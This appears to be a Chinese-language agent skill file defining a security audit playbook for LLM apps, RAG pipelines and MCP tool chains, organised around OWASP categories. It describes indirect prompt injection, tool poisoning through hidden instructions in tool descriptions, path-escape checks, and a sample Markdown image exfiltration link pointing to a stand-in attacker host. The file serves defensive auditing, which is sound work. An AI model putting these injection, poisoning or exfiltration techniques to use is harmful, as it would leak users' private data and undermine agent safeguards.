---
name: sec-llm-redteam
description: AI Agent、提示词注入与 MCP 工具链安全审计（OWASP LLM Top 10 / ASI）
category: security
---

# AI Agent 与 MCP 工具链安全审计（LLM & Agentic Security Playbook）

对标 **OWASP Top 10 for LLM Applications (2025)** 与 **OWASP Agentic Security Initiative (ASI)**，专用于评估 AI 应用、RAG 管线、Agent Skill 与 MCP Server 的安全边界。

## 核心审计维度

1. **直接与间接提示词注入（LLM01: Prompt Injection）**
   - 追踪外部不可信数据（网页抓取结果、邮件/工单正文、文档附件、Git 仓库 README、数据库记录）进入模型上下文的路径；检查是否与高权限工具（Shell 执行、文件写入、外部网络发送、凭证读取）处于同一未隔离权限域（Lethal Trifecta：私有数据访问 + 不可信输入暴露 + 外部外联/执行能力）。

2. **过度代理与工具投毒（LLM06: Excessive Agency & MCP Tool Poisoning）**
   - 审计 MCP Server 与 Tool Schema：
     - 工具描述（`description` / `instructions`）是否可被远端动态篡改并夹带隐藏指令（Tool Poisoning / Rug Pull）；
     - 本地工具执行器是否在宿主侧强制校验 JSON Schema、工作区路径边界（防符号链接与 `..` 逃逸）及审批策略，而非仅依赖模型自律。

3. **敏感信息泄露与输出不安全处理（LLM02 / LLM05）**
   - 检查模型输出渲染到前端 DOM、Markdown 链接（`javascript:` / `file:` / 图片外带 Markdown Exfiltration `![](https://attacker/leak?q=...)`）或拼入后端 SQL/Shell 时的二次注入风险。
